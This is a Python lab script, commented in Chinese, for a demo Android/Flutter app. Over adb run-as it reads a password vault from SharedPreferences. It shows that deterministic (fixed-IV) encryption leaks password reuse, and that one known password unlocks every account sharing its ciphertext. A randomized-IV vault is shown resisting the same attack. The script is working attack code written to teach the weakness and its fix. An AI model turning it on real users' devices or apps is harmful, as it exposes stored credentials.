"""
leak_vault.py — M3.5 階 1 攻擊:對決定性加密 vault 做相等性洩漏 + crib 還原。

威脅模型:與 M2/M3 相同 —— 特權本機**只讀**(run-as / root),不碰金鑰。
攻擊不取得金鑰(金鑰在 Keystore),純靠「相同明文 → 相同密文」洩漏。

兩層展示:
  ① 無條件:相等性洩漏 → 偵測密碼重用(不需任何已知)
  ② 有前提:已知一筆(crib)→ 沿相同密文級聯還原整群

用法:
    python leak_vault.py --pkg com.example.secure_agent
"""
import argparse
import re
import subprocess
import sys
from collections import defaultdict

if hasattr(sys.stdout, "reconfigure"):  # Windows cp950 → UTF-8
    sys.stdout.reconfigure(encoding="utf-8")
    sys.stderr.reconfigure(encoding="utf-8")

PREF_FILE = "FlutterSharedPreferences.xml"
# crib:攻擊者已知「目標 vault 裡某一筆」的明文(來源:別處外洩 / 弱預設 / 自有帳號)
KNOWN_CRIB = {"gmail.com": "hunter2"}


def adb(*args, check=False):
    return subprocess.run(["adb", *args], capture_output=True, text=True, check=check)


def read_prefs(pkg: str) -> str:
    r = adb("shell", f"run-as {pkg} cat shared_prefs/{PREF_FILE}")
    if r.returncode != 0 or not r.stdout:
        print(f"[!] 讀取失敗:{r.stderr.strip()}", file=sys.stderr)
        sys.exit(1)
    return r.stdout


def extract_vault(prefs_xml: str, key: str) -> dict:
    """從 SharedPreferences XML 抓出 vault_* 的 JSON(account → 密文字串)。"""
    m = re.search(rf'name="flutter\.{key}">(.*?)</string>', prefs_xml, re.S)
    if not m:
        return {}
    import json
    return json.loads(m.group(1).replace("&quot;", '"'))


def analyse(name: str, vault: dict):
    print(f"\n========== {name} ==========")
    if not vault:
        print("(vault 不存在或為空)")
        return
    for acct, ct in vault.items():
        print(f"  {acct:14s} → {ct[:32]}{'…' if len(ct) > 32 else ''}")

    # ① 相等性洩漏(無條件):依密文分組
    groups = defaultdict(list)
    for acct, ct in vault.items():
        groups[ct].append(acct)
    reused = {ct: accts for ct, accts in groups.items() if len(accts) > 1}

    print("\n[① 相等性洩漏 — 無需任何已知]")
    if reused:
        for ct, accts in reused.items():
            print(f"  ⚠️ 密碼重用:{accts}(密文相同 → 明文相同)")
    else:
        print("  ✅ 所有密文皆不同 → 看不出任何重用(IND-CPA 成立)")

    # ② crib 級聯還原(有前提):用一筆已知標記其密文群
    print("\n[② crib 還原 — 前提:已知一筆明文]")
    recovered = {}
    for crib_acct, crib_pw in KNOWN_CRIB.items():
        ct = vault.get(crib_acct)
        if ct is None:
            continue
        for acct in groups.get(ct, []):
            recovered[acct] = crib_pw
    if recovered:
        print(f"  已知 crib:{KNOWN_CRIB}")
        for acct, pw in recovered.items():
            tag = "(crib 本身)" if acct in KNOWN_CRIB else "← 級聯還原"
            print(f"  🔓 {acct:14s} 密碼 = {pw}  {tag}")
    else:
        print("  ✅ crib 無法擴散(密文各異)→ 還原失敗")

    print(f"\n  小結:重用群 {len(reused)} 組、還原 {len(recovered)} 筆"
          f"(全程未取得金鑰)")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--pkg", default="com.example.secure_agent")
    args = ap.parse_args()

    prefs = read_prefs(args.pkg)
    vuln = extract_vault(prefs, "vault_vuln")
    secure = extract_vault(prefs, "vault_secure")

    analyse("脆弱 vault(決定性加密,固定 IV)", vuln)
    analyse("防禦 vault(隨機化加密,每筆隨機 IV)", secure)

    print("\n========== 結論 ==========")
    print("決定性 → 相等性/重用洩漏、crib 可級聯還原;金鑰始終在硬體偷不到。")
    print("隨機化 → 相同密碼也產生不同密文,洩漏與還原皆失效。")


if __name__ == "__main__":
    main()
